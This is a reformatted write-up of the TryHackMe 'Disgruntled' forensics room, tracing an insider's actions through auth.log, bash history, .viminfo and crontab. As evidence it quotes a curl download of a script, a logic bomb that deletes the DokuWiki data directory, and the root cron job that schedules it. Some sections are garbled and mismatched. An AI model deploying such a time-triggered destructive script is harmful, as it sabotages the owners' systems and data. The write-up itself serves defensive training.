# TryHackMe | Disgruntled | Write-Up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7FB9B41FC4236DE5`
> Repository: url/blog-michweb-de-3588ddeffe
> Original path: https://blog.michweb.de/2024/03/31/tryhackme-disgruntled-write-up/
> Source: https://blog.michweb.de/2024/03/31/tryhackme-disgruntled-write-up/
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `log_analysis`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Hey, kid! Good, you’re here! Not sure if you’ve seen the news, but an employee from the IT department of one of our clients (CyberT) got arrested by the police. The guy was running a successful phishing operation as a side gig. CyberT wants us to check if this person has done anything malicious to any of their assets. Get set up, grab a cup of coffee, and meet me in the conference room. Connecting to the machine Start the virtual machine in split-screen view by clicking on the green “Start Machine” button on the upper right section of this task. Alternatively, you can connect to the VM using the credentials below via “ssh”. Credentials for the VM* I used TryHackMe’s AttackBox to solve this room. Connecting to the server*

## Concept

Hey, kid! Good, you’re here! Not sure if you’ve seen the news, but an employee from the IT department of one of our clients (CyberT) got arrested by the police. The guy was running a successful phishing operation as a side gig. CyberT wants us to check if this person has done anything malicious to any of their assets. Get set up, grab a cup of coffee, and meet me in the conference room. Connecting to the machine Start the virtual machine in split-screen view by clicking on the green “Start Machine” button on the upper right section of this task. Alternatively, you can connect to the VM using the credentials below via “ssh”. Credentials for the VM* I used TryHackMe’s AttackBox to solve this room. Connecting to the server*

## Objective

Reproduce the documented solution for TryHackMe | Disgruntled | Write-Up and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- The user installed a package on the machine using elevated privileges. According to the logs, what is the full COMMAND?
- The user installed a package on the machine using elevated privileges. According to the logs, what is the full COMMAND? (command 2)
- The user installed a package on the machine using elevated privileges. According to the logs, what is the full COMMAND? (command 3)
- Which user was created after the package from the previous task was installed?

## Tools

curl, file

## Phases

### privilege_escalation: The user installed a package on the machine using elevated privileges. According to the logs, what is the full COMMAND?

To investigate the logs, I used cat /var/log/auth.log to see everything that was done on the server using elevated privileges. The output can be seen below. Now, that’s a lot of uninteresting logs. I was interested in the COMMANDS that were used, so I ran cat /var/log/auth.log | grep -i command to filter for the commands used on the server. About 30 lines were enough to manually read through them, but using cat /var/log/auth.log | grep -i command | grep -i install I could narrow it down to just

```bash
Dec 22 07:56:12 ip-10-10-158-38 useradd[1000]: new group: name=ubuntu, GID=1000
Dec 22 07:56:12 ip-10-10-158-38 useradd[1000]: new user: name=ubuntu, UID=1000, GID=1000, home=/home/ubuntu, shell=/bin/bash
Dec 22 07:56:12 ip-10-10-158-38 useradd[1000]: add 'ubuntu' to group 'adm'
Dec 22 07:56:12 ip-10-10-158-38 useradd[1000]: add 'ubuntu' to group 'dialout'
Dec 22 07:56:12 ip-10-10-158-38 useradd[1000]: add 'ubuntu' to group 'cdrom'
Dec 22 07:56:12 ip-10-10-158-38 useradd[1000]: add 'ubuntu' to group 'floppy'
Dec 22 07:56:12 ip-10-10-158-38 useradd[1000]: add 'ubuntu' to group 'sudo'
Dec 22 07:56:12 ip-10-10-158-38 useradd[1000]: add 'ubuntu' to group 'audio'
Dec 22 07:56:12 ip-10-10-158-38 useradd[1000]: add 'ubuntu' to group 'dip'
Dec 22 07:56:12 ip-10-10-158-38 useradd[1000]: add 'ubuntu' to group 'video'
Dec 22 07:56:12 ip-10-10-158-38 useradd[1000]: add 'ubuntu' to group 'plugdev'
Dec 22 07:56:12 ip-10-10-158-38 useradd[1000]: add 'ubuntu' to group 'lxd'
Dec 22 07:56:12 ip-10-10-158-38 useradd[1000]: add 'ubuntu' to group 'netdev'
Dec 22 07:56:12 ip-10-10-158-38 useradd[1000]: add 'ubuntu' to shadow group 'adm'
Dec 22 07:56:12 ip-10-10-158-38 useradd[1000]: add 'ubuntu' to shadow group 'dialout'
Dec 22 07:56:12 ip-10-10-158-38 useradd[1000]: add 'ubuntu' to shadow group 'cdrom'
Dec 22 07:56:12 ip-10-10-158-38 useradd[1000]: add 'ubuntu' to shadow group 'floppy'
Dec 22 07:56:12 ip-10-10-158-38 useradd[1000]: add 'ubuntu' to shadow group 'sudo'
Dec 22 07:56:12 ip-10-10-158-38 useradd[1000]: add 'ubuntu' to shadow group 'audio'
Dec 22 07:56:12 ip-10-10-158-38 useradd[1000]: add 'ubuntu' to shadow group 'dip'
Dec 22 07:56:12 ip-10-10-158-38 useradd[1000]: add 'ubuntu' to shadow group 'video'
Dec 22 07:56:12 ip-10-10-158-38 useradd[1000]: add 'ubuntu' to shadow group 'plugdev'
Dec 22 07:56:12 ip-10-10-158-38 useradd[1000]: add 'ubuntu' to shadow group 'lxd'
Dec 22 07:56:12 ip-10-10-158-38 useradd[1000]: add 'ubuntu' to shadow group 'netdev'
Dec 22 07:56:12 ip-10-10-158-38 passwd[1007]: password for 'ubuntu' changed by 'root'
Dec 22 07:56:12 ip-10-10-158-38 systemd-logind[1065]: Watching system buttons on /dev/input/event0 (Power Button)
Dec 22 07:56:12 ip-10-10-158-38 systemd-logind[1065]: Watching system buttons on /dev/input/event1 (Sleep Button)
Dec 22 07:56:12 ip-10-10-158-38 systemd-logind[1065]: Watching system buttons on /dev/input/event2 (AT Translated Set 2 keyboard)
Dec 22 07:56:12 ip-10-10-158-38 systemd-logind[1065]: New seat seat0.
Dec 22 07:56:12 ip-10-10-158-38 sshd[1197]: Server listening on 0.0.0.0 port 22.
Dec 22 07:56:12 ip-10-10-158-38 sshd[1197]: Server listening on :: port 22.
Dec 22 07:56:15 ip-10-10-158-38 systemd-logind[1065]: Watching system buttons on /dev/input/event1 (Sleep Button)
Dec 22 07:56:15 ip-10-10-158-38 systemd-logind[1065]: Watching system buttons on /dev/input/event0 (Power Button)
Dec 22 07:56:15 ip-10-10-158-38 systemd-logind[1065]: Watching system buttons on /dev/input/event2 (AT Translated Set 2 keyboar
```

**Expected:** output can be seen below.

### privilege_escalation: The user installed a package on the machine using elevated privileges. According to the logs, what is the full COMMAND? (command 2)

To investigate the logs, I used cat /var/log/auth.log to see everything that was done on the server using elevated privileges. The output can be seen below. Now, that’s a lot of uninteresting logs. I was interested in the COMMANDS that were used, so I ran cat /var/log/auth.log | grep -i command to filter for the commands used on the server. About 30 lines were enough to manually read through them, but using cat /var/log/auth.log | grep -i command | grep -i install I could narrow it down to just

```bash
Dec 22 07:56:27 ip-10-10-158-38 sudo:   ubuntu : TTY=pts/0 ; PWD=<REDACTED_SECRET> ; USER=root ; COMMAND=/bin/date -s last year
Dec 22 07:56:36 ip-10-10-158-38 sudo:   ubuntu : TTY=pts/0 ; PWD=<REDACTED_SECRET> ; USER=root ; COMMAND=/bin/nano /etc/ssh/sshd_config
Dec 22 07:57:45 ip-10-10-158-38 sudo:   ubuntu : TTY=pts/0 ; PWD=<REDACTED_SECRET> ; USER=root ; COMMAND=/bin/systemctl restart ssh
Dec 22 07:58:09 ip-10-10-158-38 sudo:   ubuntu : TTY=pts/0 ; PWD=<REDACTED_SECRET> ; USER=root ; COMMAND=/usr/sbin/useradd -m cybert -s /bin/bash
Dec 22 07:58:14 ip-10-10-158-38 sudo:   ubuntu : TTY=pts/0 ; PWD=<REDACTED_SECRET> ; USER=root ; COMMAND=/usr/bin/passwd cybert
Dec 22 07:58:24 ip-10-10-158-38 sudo:   ubuntu : TTY=pts/0 ; PWD=<REDACTED_SECRET> ; USER=root ; COMMAND=/usr/sbin/visudo
Dec 28 06:17:30 ip-10-10-168-55 sudo:   cybert : TTY=pts/0 ; PWD=<REDACTED_SECRET> ; USER=root ; COMMAND=/usr/bin/apt install dokuwiki
Dec 28 06:18:12 ip-10-10-168-55 sudo:   cybert : TTY=pts/0 ; PWD=<REDACTED_SECRET> ; USER=root ; COMMAND=/bin/rm /var/lib/dpkg/lock
Dec 28 06:18:17 ip-10-10-168-55 sudo:   cybert : TTY=pts/0 ; PWD=<REDACTED_SECRET> ; USER=root ; COMMAND=/usr/bin/dpkg --configure -a
Dec 28 06:18:33 ip-10-10-168-55 sudo:   cybert : TTY=pts/0 ; PWD=<REDACTED_SECRET> ; USER=root ; COMMAND=/usr/bin/lsof /var/lib/dpkg/lock
Dec 28 06:18:36 ip-10-10-168-55 sudo:   cybert : TTY=pts/0 ; PWD=<REDACTED_SECRET> ; USER=root ; COMMAND=/usr/bin/lsof /var/lib/dpkg/lock-frontend
Dec 28 06:18:47 ip-10-10-168-55 sudo:   cybert : TTY=pts/0 ; PWD=<REDACTED_SECRET> ; USER=root ; COMMAND=/bin/rm /var/lib/dpkg/lock-frontend
Dec 28 06:18:52 ip-10-10-168-55 sudo:   cybert : TTY=pts/0 ; PWD=<REDACTED_SECRET> ; USER=root ; COMMAND=/usr/bin/dpkg --configure -a
Dec 28 06:19:01 ip-10-10-168-55 sudo:   cybert : TTY=pts/0 ; PWD=<REDACTED_SECRET> ; USER=root ; COMMAND=/usr/bin/apt install dokuwiki
Dec 28 06:20:46 ip-10-10-168-55 sudo:   cybert : TTY=pts/0 ; PWD=<REDACTED_SECRET> ; USER=root ; COMMAND=/bin/chown www-data:www-data /usr/share/dokuwiki
Dec 28 06:20:55 ip-10-10-168-55 sudo:   cybert : TTY=pts/0 ; PWD=<REDACTED_SECRET> ; USER=root ; COMMAND=/bin/chown www-data:www-data /usr/share/dokuwiki/VERSION /usr/share/dokuwiki/bin /usr/shar
e/dokuwiki/doku.php /usr/share/dokuwiki/feed.php /usr/share/dokuwiki/inc /usr/share/dokuwiki/index.php /usr/share/dokuwiki/install.php /usr/share/dokuwiki/lib /usr/share/dokuwiki/vendor -R
Dec 28 06:21:05 ip-10-10-168-55 sudo:   cybert : TTY=pts/0 ; PWD=<REDACTED_SECRET> ; USER=root ; COMMAND=/bin/chown www-data:www-data /var/lib/dokuwiki
Dec 28 06:21:14 ip-10-10-168-55 sudo:   cybert : TTY=pts/0 ; PWD=<REDACTED_SECRET> ; USER=root ; COMMAND=/bin/chown www-data:www-data /var/lib/dokuwiki/acl /var/lib/dokuwiki/data /var/lib/dokuwik
i/inc /var/lib/dokuwiki/lib -R
Dec 28 06:21:20 ip-10-10-168-55 sudo:   cybert : TTY=pts/0 ; PWD=<REDACTED_SECRET> ; USER=root ; COMMAND=/bin/ln -s /var/lib/dokuwiki/data /usr/share/dokuwiki/data
Dec 28 06:21:28 ip-10-10-168-5
```

**Expected:** output can be seen below.

### privilege_escalation: The user installed a package on the machine using elevated privileges. According to the logs, what is the full COMMAND? (command 3)

To investigate the logs, I used cat /var/log/auth.log to see everything that was done on the server using elevated privileges. The output can be seen below. Now, that’s a lot of uninteresting logs. I was interested in the COMMANDS that were used, so I ran cat /var/log/auth.log | grep -i command to filter for the commands used on the server. About 30 lines were enough to manually read through them, but using cat /var/log/auth.log | grep -i command | grep -i install I could narrow it down to just

```bash
Dec 28 06:17:30 ip-10-10-168-55 sudo:   cybert : TTY=pts/0 ; PWD=<REDACTED_SECRET> ; USER=root ; COMMAND=/usr/bin/apt install dokuwiki
Dec 28 06:19:01 ip-10-10-168-55 sudo:   cybert : TTY=pts/0 ; PWD=<REDACTED_SECRET> ; USER=root ; COMMAND=/usr/bin/apt install dokuwiki
Dec 28 06:20:55 ip-10-10-168-55 sudo:   cybert : TTY=pts/0 ; PWD=<REDACTED_SECRET> ; USER=root ; COMMAND=/bin/chown www-data:www-data /usr/share/dokuwiki/VERSION /usr/share/dokuwiki/bin /usr/shar
e/dokuwiki/doku.php /usr/share/dokuwiki/feed.php /usr/share/dokuwiki/inc /usr/share/dokuwiki/index.php /usr/share/dokuwiki/install.php /usr/share/dokuwiki/lib /usr/share/dokuwiki/vendor -R
```

**Expected:** output can be seen below.

### analysis: Which user was created after the package from the previous task was installed?

For this, I looked at the commands using cat /var/log/auth.log | grep -i command again, but skipped anything related to dokuwiki, i.e. anything between installing dokuwiki and the last mention of dokuwiki: The culprit created a user right after finishing the setup of dokuwiki. That is line 2 of the above log. The command used was /usr/sbin/adduser it-admin. Answer: it-admin

```bash
Dec 28 06:22:37 ip-10-10-168-55 sudo:   cybert : TTY=pts/0 ; PWD=<REDACTED_SECRET> ; USER=root ; COMMAND=/bin/systemctl reload apache2
Dec 28 06:26:52 ip-10-10-168-55 sudo:   cybert : TTY=pts/0 ; PWD=<REDACTED_SECRET> ; USER=root ; COMMAND=/usr/sbin/adduser it-admin
Dec 28 06:27:34 ip-10-10-168-55 sudo:   cybert : TTY=pts/0 ; PWD=<REDACTED_SECRET> ; USER=root ; COMMAND=/usr/sbin/visudo
Dec 28 06:29:14 ip-10-10-168-55 sudo: it-admin : TTY=pts/0 ; PWD=<REDACTED_SECRET> ; USER=root ; COMMAND=/usr/bin/vi bomb.sh
Dec 28 06:30:10 ip-10-10-168-55 sudo: it-admin : TTY=pts/0 ; PWD=<REDACTED_SECRET> ; USER=root ; COMMAND=/bin/nano /etc/crontab
Dec 28 07:01:22 ip-10-10-117-219 sudo:   cybert : TTY=pts/0 ; PWD=<REDACTED_SECRET> ; USER=root ; COMMAND=/usr/bin/passwd root
Dec 28 07:01:30 ip-10-10-117-219 sudo:   cybert : TTY=pts/0 ; PWD=<REDACTED_SECRET> ; USER=root ; COMMAND=/usr/bin/passwd root
Dec 28 07:14:07 ip-10-10-243-54 sudo:   cybert : TTY=pts/0 ; PWD=<REDACTED_SECRET> ; USER=root ; COMMAND=/bin/nano /etc/ssh/sshd_config
Dec 28 07:14:27 ip-10-10-243-54 sudo:   cybert : TTY=pts/0 ; PWD=<REDACTED_SECRET> ; USER=root ; COMMAND=/usr/sbin/service sshd restart
```

### analysis: What is the command used that created the file bomb.sh?

Now, the root user (or more accurately: a user using elevated privileges) accessed the bomb.sh file in the home directory of the it-admin user, but since the creation of the file is not shown in the auth.log, I looked in the it-admin user’s bash history to see how that user perhaps created the file. I used cat /home/it-admin/.bash_history to view the bash history. As can be seen on line 2, the file was created by being downloaded using the curl command. Answer: curl {target_ip}:8080/bomb.sh --o

```bash
whoami
curl {target_ip}:8080/bomb.sh --output bomb.sh
ls
ls -la
cd ~/
curl {target_ip}:8080/bomb.sh --output bomb.sh
sudo vi bomb.sh
ls
rm bomb.sh
sudo nano /etc/crontab
exit
```

**Expected:** shown in the auth.

### analysis: The file was renamed and moved to a different directory. What is the full path of this file now?

At first I thought about just looking inside the crontab because after having edited the bomb.sh file, the culprit changed the crontab file, so I assumed they added a cron job to run the .sh file with the new name. However, to know for sure which file in the crontab is the .sh file formerly known as bomb.sh, I looked inside the .viminfo file to see what the culprit did to the file and how they saved it. To read the contents of the .viminfo file, I used this command: cat /home/it-admin/.viminfo L

```bash
# This viminfo file was generated by Vim 8.0.
# You may edit it if you're careful!

# Viminfo version
|1,4

# Value of 'encoding' when this file was written
*encoding=utf-8

# hlsearch on (H) or off (h):
~h
# Command Line History (newest to oldest):
:q!
|2,0,1672208992,,"q!"
:saveas /bin/os-update.sh
|2,0,1672208983,,"saveas /bin/os-update.sh"

# Search String History (newest to oldest):

# Expression History (newest to oldest):

# Input Line History (newest to oldest):

# Debug Line History (newest to oldest):

# Registers:

# File marks:
'0  6  0  /bin/os-update.sh
|4,48,6,0,1672208992,"/bin/os-update.sh"

# Jumplist (newest first):
-'  6  0  /bin/os-update.sh
|4,39,6,0,1672208992,"/bin/os-update.sh"
-'  1  0  /bin/os-update.sh
|4,39,1,0,1672208955,"/bin/os-update.sh"

# History of marks within files (newest to oldest):

/bin/os-update.sh
* 1672208988 0
" 6 0
```

**Expected:** shows how the culprit saved the .

### analysis: When was the file from the previous question last modified? (Format: Month Day HH:MM)

I checked if the file was still in /bin/os-update.sh, which it was, so to see the fulle date and time, I used ls -l --full-time /bin/os-update.sh, which showed: I didn’t bother getting the correct format with a single command, so I just adjusted it manually. Answer: Dec 28 06:29

```bash
-rw-r--r-- 1 root root 325 2022-12-28 06:29:43.998004273 +0000 /bin/os-update.sh
```

**Expected:** showed: I didn’t bother getting the correct format with a single command, so I just adjusted it manually.

### analysis: What is the name of the file that will get created when the file from the first question executes?

To answer that question, I took a look inside the os-update.sh file using cat /bin/os-update.sh. Seems like that employee really didn’t like their workplace. Or maybe they just didn’t like to install dokuwiki? Anyways, line 7 shows that the text is written to a file called /goodbye.txt. Answer: /goodbye.txt

```bash
# 2022-06-05 - Initial version
# 2022-10-11 - Fixed bug
# 2022-10-15 - Changed from 30 days to 90 days
OUTPUT=`last -n 1 it-admin -s "-90days" | head -n 1`
if [ -z "$OUTPUT" ]; then
        rm -r /var/lib/dokuwiki
        echo -e "I TOLD YOU YOU'LL REGRET THIS!!! GOOD RIDDANCE!!! HAHAHAHA\n-mistermeist3r" > /goodbye.txt
fi
```

**Expected:** shows that the text is written to a file called /goodbye.

### analysis: At what time will the malicious file trigger? (Format: HH:MM AM/PM)

As mentioned on task 5, a cron job was created, which can be seen in both the auth.log as well as the .bash_history. To see the content of the current crontab file, I used cat /etc/crontab. Line 15 shows that the /bin/os-update.sh file is scheduled to be executed on every 0th minute of every 8th hour every month on every day of the month. Answer: 08:00 AM

```bash
# /etc/crontab: system-wide crontab
# Unlike any other crontab you don't have to run the `crontab'
# command to install the new version when you edit this file
# and files in /etc/cron.d. These files also have username fields,
# that none of the other crontabs do.

SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin

# m h dom mon dow user command
17 * * * * root cd / && run-parts --report /etc/cron.hourly
25 6 * * * root test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )
47 6 * * 7 root test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.weekly )
52 6 1 * * root test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.monthly )
0 8 * * * root /bin/os-update.sh
#
```

**Expected:** shows that the /bin/os-update.

## Source

- Repository: `url/blog-michweb-de-3588ddeffe`
- Path: `https://blog.michweb.de/2024/03/31/tryhackme-disgruntled-write-up/`
- Commit: ``
- URL: https://blog.michweb.de/2024/03/31/tryhackme-disgruntled-write-up/

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
